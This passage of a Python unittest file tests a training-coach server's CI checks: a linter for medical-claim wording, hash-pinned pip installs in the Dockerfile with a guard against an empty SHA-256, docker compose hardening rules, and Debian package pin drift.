            self.assertNotIn(skipped, out)

    def test_the_red_flag_referral_and_the_advice_texts_pass(self):
        texts = daily_status_constants(
            "RED_FLAG_REFERRAL_EN",
            "PAIN_CAP_ADVICE_EN",
            "PAIN_CAP_ADVICE_BY_DATE_EN",
            "PAIN_CAP_ADVICE_CHECKIN_EN",
            "CAP_ADVICE_NOSE_THROAT_EN",
            "CAP_ADVICE_FEEL_EN",
        )
        self.assertIn("doctor's check", texts[0])
        self.assertIn("emergency number", texts[0])
        for text in texts:
            self.assertEqual(self.cc.claims_hits(text), [], text)
        for referral in (
            "Seek medical care today.",
            "Get medical help now.",
            "It needs medical attention.",
            "See a physiotherapist or doctor.",
            "\u05e6\u05e8\u05d9\u05da \u05d1\u05d3\u05d9\u05e7\u05d4 \u05e8\u05e4\u05d5\u05d0\u05d9\u05ea",
        ):
            self.assertEqual(self.cc.claims_hits(referral), [], referral)

    def test_negation(self):
        for text in (
            "Training guidance, not medical advice.",
            "Training data only, not medical advice.",
            "Symptoms are one of three groups, never a diagnosis.",
            "The server does not diagnose.",
            "It gives no injury-risk score.",
            "It isn't medical.",
            "\u05d6\u05d4 \u05dc\u05d0 \u05d9\u05d9\u05e2\u05d5\u05e5 \u05e8\u05e4\u05d5\u05d0\u05d9",
        ):
            self.assertEqual(self.cc.claims_hits(text), [], text)
        for text, word in (
            ("Your HRV is abnormal.", "abnormal"),
            ("Do not ignore an abnormal value.", "abnormal"),
            ("Not now: this is a diagnosis.", "diagnosis"),
            ("This is medical advice.", "medical"),
            ("Medically, rest.", "Medically"),
            ("\u05d9\u05e9 \u05dc\u05da \u05de\u05d7\u05dc\u05d4", "\u05de\u05d7\u05dc\u05d4"),
        ):
            self.assertEqual([w for _, w, _ in self.cc.claims_hits(text)], [word], text)

    def test_whole_words_only(self):
        for text in (
            "garmin-mcp-auth --diagnose prints the token paths",
            "fluid and secure",
            "chest_fever_aches",
            "a curved course",
            "treat them as data",
            "HR drift / cardiac drift coefficient",
        ):
            self.assertEqual(self.cc.claims_hits(text), [], text)
        for text, word in (
            ("signs of overtraining", "signs of overtraining"),
            ("risk of injury", "risk of injury"),
            ("You may have the flu.", "flu"),
            ("a cardiac event", "cardiac"),
            ("treat the pain with rest", "treat the pain"),
        ):
            self.assertEqual([w for _, w, _ in self.cc.claims_hits(text)], [word], text)

    def test_inference_wording(self):
        # Reading a value or a feeling as a condition, and the condition words 1.4.0 added.
        for text, word in (
            ("A high resting HR can mean an illness.", "mean an illness"),
            ("Low HRV means illness.", "means illness"),
            ("This suggests an infection.", "suggests an infection"),
            ("You may be getting sick.", "getting sick"),
            ("You are probably overtrained.", "overtrained"),
            ("These are signs of overreaching.", "signs of overreaching"),
            ("You're likely overreaching.", "likely overreaching"),
            ("It may be a cold.", "a cold"),
            ("The tendon is inflamed.", "inflamed"),
            ("Skip NSAIDs before the race.", "NSAIDs"),
            ("You look dehydrated.", "dehydrated"),
            ("Check your blood pressure.", "blood pressure"),
            ("An irregular heart rhythm shows here.", "irregular heart rhythm"),
            ("אתה חולה", "חולה"),
            ("This means you are ill.", "means you are ill"),
            ("You have a cold, so rest.", "a cold"),
        ):
            self.assertEqual([w for _, w, _ in self.cc.claims_hits(text)], [word], text)
        for text in (
            "Garmin's training status: overreaching.",
            "a cold morning run",
            "לך לבית חולים",  # go to hospital: a referral
            "בית-חולים",  # hospital, with a hyphen
            "The athlete's own words for illness symptoms.",
            "a cold, wet run",
            "It indicates ill-fitting shoes.",
            "If you feel sick, skip training.",
            "Don't train if you're getting sick.",
        ):
            self.assertEqual(self.cc.claims_hits(text), [], text)

    def test_negated_reassurance_still_fails(self):
        # "No sign of illness" reassures about a condition: the negation does not clear it.
        for text in (
            "There is no sign of illness today.",
            "Without any evidence of infection, train.",
            "That is not a sign of illness.",
            "It isn't a sign of illness.",
            "It isn\u2019t a sign of overtraining.",
        ):
            self.assertEqual([k for _, _, k in self.cc.claims_hits(text)], ["reassurance"], text)

    def test_skills_and_joined_literals_are_linted(self):
        code, out = self.run_claims(
            {
                "ext/skills/a/SKILL.md": "---\nname: a\n---\nLow HRV can mean an illness.\n",
                "ext/skills/a/notes.txt": "abnormal\n",
                "ext/a.py": (
                    'A = "Your value is ab" + "normal."\nB = (f"{1} looks like a diag" "nosis")\nC = "x" + str(1)\n'
                ),
            }
        )
        self.assertEqual(code, 1, out)
        self.assertIn("ext/skills/a/SKILL.md:4: 'mean an illness' (diagnosis)", out)
        self.assertIn("ext/a.py:1: 'abnormal' (diagnosis)", out)
        self.assertIn("ext/a.py:2: 'diagnosis' (diagnosis)", out)
        self.assertNotIn("notes.txt", out)

    def test_the_allowlist_allows_its_words_and_fails_when_unused(self):
        allow = (("atrial fibrillation alert", "a test entry"),)
        files = {"ext/a.py": 'A = "Garmin\'s Atrial  Fibrillation alert is on."\n'}
        with mock.patch.object(self.cc, "CLAIMS_ALLOW", allow):
            used = set()
            self.assertEqual(self.cc.claims_hits("an atrial fibrillation alert", used), [])
            self.assertEqual(used, {0})
            self.assertEqual(self.run_claims(files)[0], 0)
            code, out = self.run_claims({"ext/a.py": 'A = "fine"\n'})
        self.assertEqual(code, 1)
        self.assertIn("no text uses any more", out)
        self.assertEqual(self.run_claims(files)[0], 1)

    def test_a_module_that_does_not_parse_fails(self):
        code, out = self.run_claims({"ext/a.py": "def (:\n"})
        self.assertEqual(code, 1)
        self.assertIn("ext/a.py: does not parse", out)


class InstallFull(unittest.TestCase):
    """install-full replays the Dockerfile's pip steps in order: hashed packages first, the index never."""

    REF = "0" * 40
    SHA = "a" * 64
    URL = f"https://github.com/Taxuspt/garmin_mcp/archive/{REF}.tar.gz"
    UPSTREAM = (
        '"garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/${GARMIN_MCP_REF}.tar.gz'
        '#sha256=${GARMIN_MCP_SHA256}"'
    )
    # The first command of the RUN that installs upstream: stop unless GARMIN_MCP_SHA256 is 64 hex characters.
    GUARD = (
        'RUN if [ "${#GARMIN_MCP_SHA256}" -ne 64 ] || [ -z "${GARMIN_MCP_SHA256##*[!0-9a-f]*}" ]; then \\\n'
        '        echo "GARMIN_MCP_SHA256 must be 64 hex characters" >&2; \\\n'
        "        exit 1; \\\n"
        "    fi \\\n    && "
    )

    def setUp(self):
        self.cc = load()

    def dockerfile(self, run):
        return (
            f"ARG GARMIN_MCP_REF={self.REF}\nARG GARMIN_MCP_SHA256={self.SHA}\n"
            "COPY constraints.txt /tmp/constraints.txt\n"
            "COPY config/requirements-build.txt /tmp/requirements-build.txt\n"
            "COPY config/requirements-core.txt /tmp/requirements-core.txt\n" + run
        )

    def test_the_repo_dockerfile_installs_by_hash_before_the_offline_check(self):
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            steps = self.cc.dockerfile_installs(f.read())
        kinds = [(words[0], "--require-hashes" in words, env) for words, env in steps]
        first_c = next(i for i, (words, _env) in enumerate(steps) if "-c" in words)
        self.assertEqual(steps[first_c][1], {"PIP_NO_INDEX": "1"})
        self.assertTrue(kinds[0][1], steps[0])  # the build backends, by hash
        self.assertIn("--no-build-isolation", steps[1][0])  # the upstream tarball
        core = next(words for words, _env in steps if any(w.endswith("requirements-core.txt") for w in words))
        self.assertIn("--no-build-isolation", core)  # fitparse's sdist
        self.assertLess(steps.index((core, {})), first_c)
        self.assertEqual(steps[first_c - 1][0][:2], ["uninstall", "--yes"])

    def test_an_index_install_before_the_hashed_one_fails(self):
        run = (
            self.GUARD
            + "pip install --require-hashes --no-deps "
            + self.UPSTREAM
            + " \\\n    && export PIP_NO_INDEX=1 \\\n"
            "    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0 \\\n"
            "    && pip install --require-hashes --no-deps -r /tmp/requirements-core.txt\n"
        )
        with self.assertRaisesRegex(ValueError, "hashed packages before"):
            self.cc.dockerfile_installs(self.dockerfile(run))

    def test_the_check_must_run_without_the_index(self):
        run = (
            self.GUARD + "pip install --require-hashes --no-deps -r /tmp/requirements-core.txt \\\n"
            "    && pip install --require-hashes --no-deps " + self.UPSTREAM + " \\\n"
            "    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0\n"
        )
        with self.assertRaisesRegex(ValueError, "PIP_NO_INDEX=1"):
            self.cc.dockerfile_installs(self.dockerfile(run))

    def test_the_upstream_archive_is_pinned_by_its_hash(self):
        # The repo's Dockerfile: the step carries the fragment, filled in, so pip checks the archive's bytes.
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            text = f.read()
        digest = self.cc.dockerfile_sha256(text)
        self.assertRegex(digest, r"^[0-9a-f]{64}$")
        upstream = [words for words, _env in self.cc.dockerfile_installs(text) if words[-1].startswith("garmin-mcp @")]
        self.assertEqual(len(upstream), 1)
        self.assertEqual(
            upstream[0][-1],
            "garmin-mcp @ %s#sha256=%s" % (self.cc.UPSTREAM_URL.format(ref=self.cc.dockerfile_ref(text)), digest),
        )
        # Without the fragment, or without the ARG, CI refuses the Dockerfile.
        tail = (
            " \\\n    && pip install --require-hashes --no-deps -r /tmp/requirements-core.txt \\\n"
            "    && export PIP_NO_INDEX=1 \\\n    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0\n"
        )
        unhashed = (
            self.GUARD
            + 'pip install --require-hashes --no-deps "garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/'
            '${GARMIN_MCP_REF}.tar.gz"' + tail
        )
        with self.assertRaisesRegex(ValueError, "SHA-256"):
            self.cc.dockerfile_installs(self.dockerfile(unhashed))
        hashed = self.GUARD + "pip install --require-hashes --no-deps " + self.UPSTREAM + tail
        self.assertTrue(self.cc.dockerfile_installs(self.dockerfile(hashed)))
        with self.assertRaisesRegex(ValueError, "GARMIN_MCP_SHA256"):
            self.cc.dockerfile_installs(self.dockerfile(hashed).replace(f"ARG GARMIN_MCP_SHA256={self.SHA}\n", ""))

    def test_both_installs_without_an_index_file_say_require_hashes(self):
        """The upstream URL and the offline re-check must say --require-hashes too: pip then refuses the URL
        without its #sha256= (an empty fragment included), and OpenSSF Scorecard counts every install pinned."""
        head = self.GUARD + "pip install --require-hashes --no-deps -r /tmp/requirements-build.txt \\\n    && "
        good_up = "pip install --require-hashes --no-deps --no-build-isolation " + self.UPSTREAM
        hashed = " \\\n    && pip install --require-hashes --no-deps -r /tmp/requirements-core.txt \\\n"
        good_c = (
            "    && export PIP_NO_INDEX=1 \\\n    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0\n"
        )
        self.assertTrue(self.cc.dockerfile_installs(self.dockerfile(head + good_up + hashed + good_c)))
        cases = (
            ("upstream", good_up.replace("--require-hashes ", ""), good_c, "pip install --require-hashes --no-deps"),
            (
                "upstream, flag last",
                good_up.replace("--require-hashes ", "") + " --require-hashes",
                good_c,
                "nothing else",
            ),
            ("re-check", good_up, good_c.replace(" --require-hashes", ""), "-c /tmp/constraints.txt --require-hashes"),
            (
                "re-check, flag last",
                good_up,
                good_c.replace(" --require-hashes mcp==2.3.0", " mcp==2.3.0 --require-hashes"),
                "-c /tmp/constraints.txt --require-hashes",
            ),
            ("re-check, no list", good_up, good_c.replace(" mcp==2.3.0", ""), "<requirements>"),
        )
        for name, up, c, message in cases:
            with self.subTest(name), self.assertRaisesRegex(ValueError, re.escape(message)):
                self.cc.dockerfile_installs(self.dockerfile(head + up + hashed + c))
        # The repo's Dockerfile: no pip install without --require-hashes, whatever its form.
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            joined = re.sub(r"\\\n", " ", f.read())
        installs = [
            " ".join(part.split())
            for line in joined.splitlines()
            if line.startswith("RUN ")
            for part in re.split(r"&&|;|\bthen\b", line[4:])
            if " ".join(part.split()).startswith("pip install")
        ]
        self.assertGreaterEqual(len(installs), 7, installs)
        for words in installs:
            self.assertIn(" --require-hashes", words)

    def test_an_empty_sha256_build_argument_stops_the_build(self):
        """`--build-arg GARMIN_MCP_SHA256=` (or an empty Railway variable) leaves `#sha256=` in the URL, and pip
        then installs any bytes: the RUN that installs upstream must first stop unless the value is 64 hex."""
        tail = (
            " \\\n    && pip install --require-hashes --no-deps -r /tmp/requirements-core.txt \\\n"
            "    && export PIP_NO_INDEX=1 \\\n    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0\n"
        )
        guarded = self.GUARD + "pip install --require-hashes --no-deps " + self.UPSTREAM + tail
        self.assertTrue(self.cc.dockerfile_installs(self.dockerfile(guarded)))
        unguarded = "RUN pip install --require-hashes --no-deps " + self.UPSTREAM + tail
        weak = self.GUARD.replace("exit 1;", "true;") + "pip install --require-hashes --no-deps " + self.UPSTREAM + tail
        bypassed = "RUN true || " + self.GUARD[4:] + "pip install --require-hashes --no-deps " + self.UPSTREAM + tail
        elsewhere = (
            self.GUARD + "pip install --require-hashes --no-deps -r /tmp/requirements-core.txt\n"
            "RUN pip install --require-hashes --no-deps " + self.UPSTREAM + " \\\n    && export PIP_NO_INDEX=1 \\\n"
            "    && pip install -c /tmp/constraints.txt --require-hashes mcp==2.3.0\n"
        )
        for name, run in (("unguarded", unguarded), ("weak", weak), ("bypassed", bypassed), ("elsewhere", elsewhere)):
            with self.subTest(name), self.assertRaisesRegex(ValueError, "64 hex characters"):
                self.cc.dockerfile_installs(self.dockerfile(run))
        # The repo's Dockerfile has the guard, and the shell refuses an empty, short or non-hex value.
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            text = f.read()
        joined = re.sub(r"\\\n", " ", text)
        (line,) = [x for x in joined.splitlines() if x.startswith("RUN ") and 'GARMIN_MCP_SHA256}"' in x]
        guard = line[4:].split("&&")[0]
        sh = shutil.which("sh")
        if sh is None:
            self.skipTest("needs sh")
        for value, ok in (
            ("", False),
            ("a" * 63, False),
            ("g" * 64, False),
            ("A" * 64, False),
            ("a" * 64 + "\n", False),
            ("a" * 64, True),
            (self.cc.dockerfile_sha256(text), True),
        ):
            with self.subTest(value=value):
                proc = subprocess.run(
                    [sh, "-c", guard],
                    env={"GARMIN_MCP_SHA256": value, "PATH": "/usr/bin:/bin"},
                    capture_output=True,
                    text=True,
                    timeout=30,
                )
                self.assertEqual(proc.returncode == 0, ok, proc.stderr)
                if not ok:
                    self.assertIn("GARMIN_MCP_SHA256 must be", proc.stderr)
        # CI's container smoke test builds with the empty value too: the build must stop at the guard.
        smoke = self.cc.read(self.cc.CI_SMOKE)
        self.assertIn('docker build --build-arg GARMIN_MCP_SHA256= -t "$IMAGE-nohash" .', smoke)
        self.assertIn("check build-empty-sha256 yes", smoke)

    def test_dry_run_prints_the_steps_in_order(self):
        out = io.StringIO()
        with redirect_stdout(out):
            self.assertEqual(self.cc.cmd_install_full(mock.Mock(dry_run=True)), 0)
        lines = [line for line in out.getvalue().splitlines() if "-m pip" in line]
        self.assertIn("requirements-build.txt", lines[0])
        self.assertIn("PIP_NO_INDEX=1 ", [line for line in lines if " -c " in line][0])

    def test_build_backends_must_not_overlap_constraints(self):
        with redirect_stdout(io.StringIO()):
            self.assertEqual(self.cc.build_pin_problems(self.cc.constraints()), [])
            problems = self.cc.build_pin_problems({"setuptools": "1.0"})
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("setuptools, which constraints.txt pins too", problems[0])


CADDY = "caddy:2.11.9@sha256:" + "b" * 64


def resolved_services(mode):
    """What `docker compose config` resolves for the stub settings, in the shape compose_problems reads."""
    app = {
        "environment": {"GARMIN_AUTH": "full", "PORT": "8080", "EDGE_CLIENT_IP_HEADER": "CF-Connecting-IP"},
        "cap_drop": ["ALL"],
        "cap_add": ["CHOWN", "DAC_OVERRIDE", "FOWNER", "KILL", "NET_BIND_SERVICE", "SETGID", "SETUID"],
        "volumes": [{"type": "volume", "source": "coach-data", "target": "/data"}],
    }
    if mode == "tunnel":
        return {
            "app": app,
            "tunnel": {"environment": {"TUNNEL_TOKEN": "ci-placeholder"}, "cap_drop": ["ALL"], "read_only": True},
        }
    edge = {
        "image": CADDY,
        "restart": "unless-stopped",
        "security_opt": ["no-new-privileges:true"],
        "cap_drop": ["ALL"],
        "cap_add": ["NET_BIND_SERVICE"],
        "command": ["caddy", "run", "--config", "/etc/caddy-edge/Caddyfile", "--adapter", "caddyfile"],
        "depends_on": {
            "app": {"condition": "service_healthy", "required": True},
            "edge-config": {"condition": "service_completed_successfully", "required": True},
        },
        "environment": {"DOMAIN": "coach.example.com", "ACME_EMAIL": "ci@example.com"},
        "logging": {"driver": "json-file", "options": {"max-size": "10m", "max-file": "3"}},
        "volumes": [
            {"type": "volume", "source": "edge-config", "target": "/etc/caddy-edge", "read_only": True},
            {"type": "volume", "source": "edge-certs", "target": "/data"},
        ],
        "ports": [
            {"mode": "ingress", "target": 80, "published": "80", "protocol": "tcp"},
            {"mode": "ingress", "target": 443, "published": "443", "protocol": "tcp"},
            {"mode": "ingress", "target": 443, "published": "443", "protocol": "udp"},
        ],
    }
    copier = {
        "image": CADDY,
        "restart": "no",
        "network_mode": "none",
        "read_only": True,
        "security_opt": ["no-new-privileges:true"],
        "cap_drop": ["ALL"],
        "cap_add": ["DAC_OVERRIDE"],
        "logging": {"driver": "json-file", "options": {"max-size": "1m", "max-file": "1"}},
        "volumes": [
            {"type": "bind", "source": "/x/config/edge.Caddyfile", "target": "/source/Caddyfile", "read_only": True},
            {"type": "volume", "source": "edge-config", "target": "/edge-config"},
        ],
    }
    return {"app": app, "edge": edge, "edge-config": copier}


class ComposeRules(unittest.TestCase):
    """compose_problems: the tunnel mode publishes nothing; the domain mode publishes 80 and 443 on the edge only."""

    def setUp(self):
        self.cc = load()

    def problems(self, services, mode):
        return self.cc.compose_problems(services, mode, CADDY if mode == "domain" else None)

    def test_the_good_shapes_pass(self):
        self.assertEqual(self.problems(resolved_services("tunnel"), "tunnel"), [])
        self.assertEqual(self.problems(resolved_services("domain"), "domain"), [])
        domain = resolved_services("domain")
        domain["edge"]["ports"] = domain["edge"]["ports"][:2]  # 443/udp is optional
        self.assertEqual(self.problems(domain, "domain"), [])

    def test_no_port_on_app_or_tunnel_in_either_mode(self):
        port = [{"mode": "ingress", "target": 8080, "published": "8080", "protocol": "tcp"}]
        for mode, name in (("tunnel", "app"), ("tunnel", "tunnel"), ("domain", "app")):
            with self.subTest(mode=mode, service=name):
                services = resolved_services(mode)
                services[name]["ports"] = port
                problems = self.problems(services, mode)
                self.assertEqual(len(problems), 1, problems)
                self.assertIn(f"{name}: publishes a port", problems[0])

    def test_app_and_tunnel_keep_only_their_capabilities(self):
        cases = (
            ("tunnel", "app", "cap_drop", None),
            ("tunnel", "app", "cap_drop", ["NET_RAW"]),
            ("tunnel", "app", "cap_add", ["CHOWN", "SETGID", "SETUID"]),
            (
                "domain",
                "app",
                "cap_add",
                ["CHOWN", "DAC_OVERRIDE", "FOWNER", "KILL", "NET_BIND_SERVICE", "SETGID", "SETUID", "NET_RAW"],
            ),
            ("tunnel", "tunnel", "cap_drop", []),
            ("tunnel", "tunnel", "cap_add", ["NET_RAW"]),
        )
        for mode, name, key, value in cases:
            with self.subTest(mode=mode, service=name, key=key, value=value):
                services = resolved_services(mode)
                services[name][key] = value
                problems = self.problems(services, mode)
                self.assertEqual(len(problems), 1, problems)
                self.assertIn(f"{name}: must drop every capability but", problems[0])
        services = resolved_services("tunnel")
        services["tunnel"]["read_only"] = False
        problems = self.problems(services, "tunnel")
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("tunnel: its file system is not read-only", problems[0])

    def test_the_edge_publishes_exactly_80_and_443(self):
        bad = (
            [{"target": 443, "published": "443", "protocol": "tcp"}],  # no 80: no certificate check
            [
                {"target": 80, "published": "80", "protocol": "tcp"},
                {"target": 443, "published": "443", "protocol": "tcp"},
                {"target": 2019, "published": "2019", "protocol": "tcp"},
            ],  # an extra port
            [
                {"target": 80, "published": "8080", "protocol": "tcp"},
                {"target": 443, "published": "443", "protocol": "tcp"},
            ],
            [
                {"target": 80, "published": "80", "protocol": "tcp", "host_ip": "127.0.0.1"},
                {"target": 443, "published": "443", "protocol": "tcp"},
            ],  # the test override's shape, not a server's
            [],
        )
        for ports in bad:
            with self.subTest(ports=ports):
                services = resolved_services("domain")
                services["edge"]["ports"] = ports
                problems = self.problems(services, "domain")
                self.assertEqual(len(problems), 1, problems)
                self.assertIn("edge: publishes", problems[0])

    def test_the_edge_gets_no_setting_of_the_app(self):
        services = resolved_services("domain")
        services["edge"]["environment"].update({"OWNER_SECRET": "x", "GARMIN_AUTH": "full"})
        problems = self.problems(services, "domain")
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("edge: gets GARMIN_AUTH, OWNER_SECRET; only DOMAIN and ACME_EMAIL", problems[0])

    def test_the_edge_settings(self):
        cases = (
            ("image", "caddy:2.11.8@sha256:" + "c" * 64, "is not the Dockerfile's"),
            ("restart", "always", "restart is 'always'"),
            ("security_opt", [], "no-new-privileges"),
            ("cap_drop", None, "capabilities"),
            ("cap_drop", ["NET_RAW"], "capabilities"),
            ("cap_add", ["NET_BIND_SERVICE", "NET_RAW"], "capabilities"),
            ("logging", {"driver": "local"}, "logs are not rotated"),
            (
                "volumes",
                [
                    {"type": "volume", "source": "edge-config", "target": "/etc/caddy-edge", "read_only": True},
                    {"type": "volume", "source": "coach-data", "target": "/data"},
                ],
                "coach-data",
            ),
            (
                "volumes",
                [
                    {"type": "volume", "source": "edge-config", "target": "/etc/caddy-edge", "read_only": True},
                    {"type": "volume", "source": "certs", "target": "/srv"},
                ],
                "volume of its own",
            ),
            ("network_mode", "host", "network_mode"),
            # R-1: the config comes from edge-config, never a host file the edge (no DAC_OVERRIDE) may not read
            (
                "volumes",
                [
                    {"type": "bind", "source": "/x/config/edge.Caddyfile", "target": "/etc/caddy/Caddyfile"},
                    {"type": "volume", "source": "edge-certs", "target": "/data"},
                    {"type": "volume", "source": "edge-config", "target": "/etc/caddy-edge", "read_only": True},
                ],
                "bind-mounts a host file",
            ),
            (
                "volumes",
                [
                    {"type": "volume", "source": "edge-config", "target": "/etc/caddy-edge"},
                    {"type": "volume", "source": "edge-certs", "target": "/data"},
                ],
                "not mounted read-only",
            ),
            ("command", ["caddy", "run", "--config", "/etc/caddy/Caddyfile"], "/etc/caddy-edge/Caddyfile"),
            ("depends_on", {"app": {"condition": "service_healthy"}}, "wait for edge-config"),
        )
        for key, value, want in cases:
            with self.subTest(key=key, value=value):
                services = resolved_services("domain")
                services["edge"][key] = value
                problems = self.problems(services, "domain")
                self.assertEqual(len(problems), 1, problems)
                self.assertIn(want, problems[0])

    def test_the_edge_config_copy_settings(self):
        cases = (
            ("image", "caddy:2.11.8@sha256:" + "c" * 64, "edge-config: image"),
            ("restart", "unless-stopped", "runs once per up"),
            ("network_mode", None, "network_mode is None"),
            ("read_only", False, "not read-only"),
            ("security_opt", [], "no-new-privileges"),
            ("cap_add", ["DAC_OVERRIDE", "DAC_READ_SEARCH"], "DAC_OVERRIDE only"),
            ("cap_drop", [], "DAC_OVERRIDE only"),
            ("environment", {"DOMAIN": "x"}, "gets DOMAIN"),
            ("logging", {}, "logs are not rotated"),
            ("ports", [{"target": 80, "published": "80"}], "publishes a port"),
            (
                "volumes",
                [
                    {"type": "bind", "source": "/x/config/edge.Caddyfile", "target": "/source/Caddyfile"},
                    {"type": "volume", "source": "edge-config", "target": "/edge-config"},
                ],
                "mounts",
            ),
            (
                "volumes",
                [
                    {
                        "type": "bind",
                        "source": "/x/config/edge.Caddyfile",
                        "target": "/source/Caddyfile",
                        "read_only": True,
                    },
                    {"type": "volume", "source": "edge-config", "target": "/edge-config"},
                    {"type": "bind", "source": "/", "target": "/host"},
                ],
                "mounts",
            ),
        )
        for key, value, want in cases:
            with self.subTest(key=key, value=value):
                services = resolved_services("domain")
                services["edge-config"][key] = value
                problems = self.problems(services, "domain")
                self.assertEqual(len(problems), 1, problems)
                self.assertIn(want, problems[0])

    def test_the_services_of_each_mode(self):
        both = dict(resolved_services("domain"), tunnel=resolved_services("tunnel")["tunnel"])
        for mode in ("tunnel", "domain"):
            with self.subTest(mode=mode):
                problems = self.problems(both, mode)
                self.assertEqual(len(problems), 1, problems)
                self.assertIn("the services are app, edge, edge-config, tunnel", problems[0])

    def test_fixed_values_and_tokens_stay_checked(self):
        for mode in ("tunnel", "domain"):
            with self.subTest(mode=mode):
                services = resolved_services(mode)
                services["app"]["environment"]["EDGE_CLIENT_IP_HEADER"] = "X-Real-IP"
                services["app"]["environment"]["TUNNEL_TOKEN"] = "x"
                problems = self.problems(services, mode)
                self.assertEqual(len(problems), 2, problems)

    def test_caddy_pins_must_be_equal(self):
        dockerfile = f"FROM {CADDY} AS caddy\nFROM python:3.12.12-slim\n"

        def compose(copier, edge):
            return f"  edge-config:\n    image: {copier}\n  edge:\n    image: {edge}\n"

        self.assertEqual(self.cc.caddy_pin_problems(dockerfile, compose(CADDY, CADDY)), [])
        for other in (CADDY.replace("b" * 64, "d" * 64), "caddy:2.11.8@sha256:" + "b" * 64, "caddy:2.11.9"):
            for pair in ((CADDY, other), (other, CADDY), (other, other)):
                with self.subTest(pair=pair):
                    problems = self.cc.caddy_pin_problems(dockerfile, compose(*pair))
                    self.assertEqual(len(problems), 1, problems)
                    self.assertIn("change them together", problems[0])
        self.assertIn("cannot read the two caddy images", self.cc.caddy_pin_problems(dockerfile, "services: {}\n")[0])
        self.assertIn(
            "cannot read the two caddy images",
            self.cc.caddy_pin_problems(dockerfile, f"  edge:\n    image: {CADDY}\n")[0],
        )

    def test_the_repository_pins_are_equal(self):
        self.assertEqual(
            self.cc.caddy_pin_problems(self.cc.read(self.cc.DOCKERFILE), self.cc.read(self.cc.COMPOSE_CADDY)), []
        )


BASE = "sha256:" + "5" * 64


class DebianPins(unittest.TestCase):
    """pin-drift: the Debian packages the Dockerfile pins on top of the python base image were chosen for that
    base's digest (DEBIAN_PINS_BASE); a moved digest fails until someone looks whether the pins can go."""

    def setUp(self):
        self.cc = load()

    def dockerfile(
        self,
        digest=BASE,
        run="RUN apt-get update \\\n    && apt-get install --yes --no-install-recommends "
        "\\\n        libssl3t64=3.5.10-1~deb13u1 \\\n        openssl=3.5.10-1~deb13u1 \\\n"
        "    && rm -rf /var/lib/apt/lists/*\n",
    ):
        return f"FROM {CADDY} AS caddy\n\nFROM python:3.12.16-slim@{digest}\n\n{run}\nRUN pip install -r /x\n"

    def test_the_pins_are_read_from_apt_get_install_only(self):
        self.assertEqual(
            self.cc.dockerfile_debian_pins(self.dockerfile()),
            {"libssl3t64": "3.5.10-1~deb13u1", "openssl": "3.5.10-1~deb13u1"},
        )
        self.assertEqual(
            self.cc.dockerfile_debian_pins(self.dockerfile(run="RUN apt-get -y install a=1 b\n")), {"a": "1"}
        )
        self.assertEqual(self.cc.dockerfile_debian_pins(self.dockerfile(run="# apt-get install a=1\nENV X=1\n")), {})

    def test_the_base_the_pins_were_made_for(self):
        self.assertEqual(self.cc.debian_pin_problems(self.dockerfile(), BASE), [])
        moved = "sha256:" + "6" * 64
        (problem,) = self.cc.debian_pin_problems(self.dockerfile(moved), BASE)
        self.assertIn(f"the python base image is now {moved}", problem)
        self.assertIn("(libssl3t64=3.5.10-1~deb13u1, openssl=3.5.10-1~deb13u1) were made for " + BASE, problem)
        self.assertIn("remove the Dockerfile's apt-get RUN and empty DEBIAN_PINS_BASE", problem)
        (problem,) = self.cc.debian_pin_problems(self.dockerfile(), "")
        self.assertIn("were made for no base", problem)

    def test_no_pins_need_no_base(self):
        self.assertEqual(self.cc.debian_pin_problems(self.dockerfile(run=""), ""), [])
        (problem,) = self.cc.debian_pin_problems(self.dockerfile(run=""), BASE)
        self.assertIn("pins no Debian package any more: set DEBIAN_PINS_BASE", problem)
        (problem,) = self.cc.debian_pin_problems("FROM python:3.12.16-slim\n", "")
        self.assertIn("cannot read one 'FROM python:<tag>@sha256:<digest>' line", problem)

    def test_the_repository_pins_openssl_for_its_base_and_lists_no_exception_for_it(self):
        text = self.cc.read(self.cc.DOCKERFILE)
        self.assertEqual(self.cc.debian_pin_problems(text, self.cc.DEBIAN_PINS_BASE), [])
        pins = self.cc.dockerfile_debian_pins(text)
        self.assertEqual(sorted(pins), ["libc-bin", "libc6", "libssl3t64", "openssl", "openssl-provider-legacy"])
        # one version per source package: glibc's two, openssl's three
        self.assertEqual(len({pins["libc-bin"], pins["libc6"]}), 1, pins)
        self.assertEqual(len({pins[n] for n in ("libssl3t64", "openssl", "openssl-provider-legacy")}), 1, pins)
        # A pinned package needs no image-scan exception: the pin is the fix.
        for vuln, _, reason in self.cc.IMAGE_SCAN_IGNORES:
            for name in pins:
                with self.subTest(vuln=vuln, name=name):
                    self.assertNotRegex(reason, rf"(?<![\w-]){re.escape(name)}(?![\w-])")

    def test_pin_drift_fails_when_the_base_moves(self):
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "DEBIAN_PINS_BASE", "sha256:" + "0" * 64),
            mock.patch.object(self.cc.sys, "argv", ["ci-checks.py", "pin-drift"]),
            redirect_stdout(out),
        ):
            code = self.cc.main()
        self.assertEqual(code, 1, out.getvalue())
        self.assertIn("the python base image is now sha256:", out.getvalue())


PGVECTOR = "pgvector/pgvector:0.8.7-pg17@sha256:" + "e" * 64


def resolved_history(mode):
    """What `docker compose config` resolves with compose.history.yaml on top, in the shape history_problems reads."""
    services = resolved_services(mode)
    build = {"context": "/x", "dockerfile": "Dockerfile", "args": {"HISTORY": "1"}}
    url = "postgresql://coach:stub@db:5432/coach"
    common = {
        "restart": "unless-stopped",
        "security_opt": ["no-new-privileges:true"],
        "cap_drop": ["ALL"],
        "cap_add": ["CHOWN", "DAC_OVERRIDE", "KILL", "SETGID", "SETUID"],
        "logging": {"driver": "json-file", "options": {"max-size": "10m", "max-file": "3"}},
    }
    services["app"].update(build=dict(build), networks={"default": None, "history": None})
